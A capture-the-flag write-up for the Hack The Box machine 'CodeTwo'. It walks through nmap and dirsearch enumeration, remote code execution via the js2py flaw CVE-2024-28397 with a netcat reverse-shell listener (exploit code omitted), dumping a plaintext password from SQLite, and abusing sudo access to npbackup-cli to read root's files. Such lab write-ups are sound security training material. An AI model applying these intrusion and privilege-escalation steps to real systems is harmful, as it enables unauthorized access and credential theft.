# CodeTwo HTB Writeup  

**Difficulty:** Easy  
**Release Date:** August 16, 2025  
**Author’s Note:** This machine is similar to *Code* (released in April 2025). Initial foothold and privilege escalation required research, but connecting the dots — especially leveraging the backup utility — made it an enjoyable challenge.  

---

## 🛠 Initial Foothold: Pwning the User  

I spawned the machine and obtained its IP address. The first step was scanning with **nmap**.  

### 🔎 Nmap Scan  

```bash
└─$ nmap -sSVC -Pn -p- 10.10.11.82
Starting Nmap 7.95 ( https://nmap.org ) at 2025-08-23 12:07 EDT
Nmap scan report for codetwo.htb (10.10.11.82)
Host is up (0.011s latency).
Not shown: 65533 closed tcp ports (reset)
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.13 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   3072 a0:47:b4:0c:69:67:93:3a:f9:b4:5d:b3:2f:bc:9e:23 (RSA)
|   256 7d:44:3f:f1:b1:e2:bb:3d:91:d5:da:58:0f:51:e5:ad (ECDSA)
|_  256 f1:6b:1d:36:18:06:7a:05:3f:07:57:e1:ef:86:b4:85 (ED25519)
8000/tcp open  http    Gunicorn 20.0.4
|_http-title: Welcome to CodeTwo
|_http-server-header: gunicorn/20.0.4
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Nmap done: 1 IP address (1 host up) scanned in 25.95 seconds
```

The service at port `8000` looked like the main entry point. I added an entry to `/etc/hosts`:  

```bash
echo "10.10.11.82 codetwo.htb" | sudo tee -a /etc/hosts
```

Visiting `http://codetwo.htb:8000` revealed a **User Registration** and **Login page**. After registering, I logged into `/dashboard`, where I found a **JavaScript sandbox**.  

---

## 🔎 Enumeration  

Before exploring the app’s functionality, I performed subdomain and directory enumeration.  

### Dirsearch  

```bash
└─$ dirsearch -u http://codetwo.htb:8000
...
[12:35:23] 302 -  199B  - /dashboard  ->  /login                           
[12:35:24] 200 -   10KB  - /download                                        
[12:35:30] 200 -  667B  - /login                                           
[12:35:30] 302 -  189B  - /logout  ->  /                                   
[12:35:37] 200 -  651B  - /register                                        
```

📌 **Result:** The `/download` endpoint caught my attention.  

### Gobuster  
Gobuster didn’t reveal useful results, so I shifted focus back to the app.  

---

## 📂 Source Code Disclosure  

The `/download` endpoint downloaded the **entire application** as a ZIP archive.  
Unpacking it revealed:  

- `app.py` (main app logic, with `js2py.disable_pyimport()` applied)  
- `requirements.txt` (listing `js2py==0.74`)  
- `instance/` directory  

From here, I researched vulnerabilities in **js2py** and found:  

> **CVE-2024-28397: js2py allows remote code execution.**  

I discovered an existing **PHP exploit** (not written by me) to leverage this RCE.  

---

## 💣 Exploitation (RCE)  

I set up a **netcat listener**:  

```bash
nc -lvnp 4444
```

Then executed the exploit code (PHP PoC):  

```php
<?php
// [PHP exploit code here — CVE-2024-28397 PoC]
// Full code omitted for brevity in this snippet
?>
```

📌 **Result:** I obtained a **reverse shell as `app` user**.  

---

## 📜 Looting Credentials  

Inside `/instance/`, I found `users.db`. Using sqlite3:  

```bash
sqlite3 users.db
sqlite> .tables
users
sqlite> SELECT * FROM users;
```

Dumping credentials revealed:  

```
marco : sweetangelbabylove
```

I used SSH to log in:  

```bash
ssh marco@10.10.11.82
```

🎉 **User flag obtained.**  

---

## 🚀 Privilege Escalation: Pwning Root  

Checking sudo privileges:  

```bash
sudo -l
```

It revealed:  

```
User marco may run the following commands on codetwo:
    (ALL) NOPASSWD: /usr/local/bin/npbackup-cli
```

### npbackup-cli Abuse  

The binary required a configuration file. I created `npbackup.conf`:  

```yaml
conf_version: "3.0"

repositories:
  myroot:
    source_dirs:
      - /home/root/
    target_dir: /tmp/myroot
    backup_type: full
    encryption: none
    compression: none

groups: {}
```

Then ran:  

```bash
sudo npbackup-cli -c /home/marco/npbackup.conf -b -f -s -v --repo-name myroot --repo-group default_group
sudo npbackup-cli -c /home/marco/npbackup.conf --repo-name myroot --repo-group default_group --dump /root/root.txt
```

🎉 **Root flag obtained.**  

---

## 🔚 Conclusion  

This machine required connecting different components:  

- Enumeration leading to **source code disclosure**  
- Exploiting **js2py RCE** for foothold  
- Looting SQLite credentials to pivot  
- Abusing **npbackup-cli** for root  

While privilege escalation took some time due to `npbackup-cli`’s complexity, the box was fun and rewarding.  
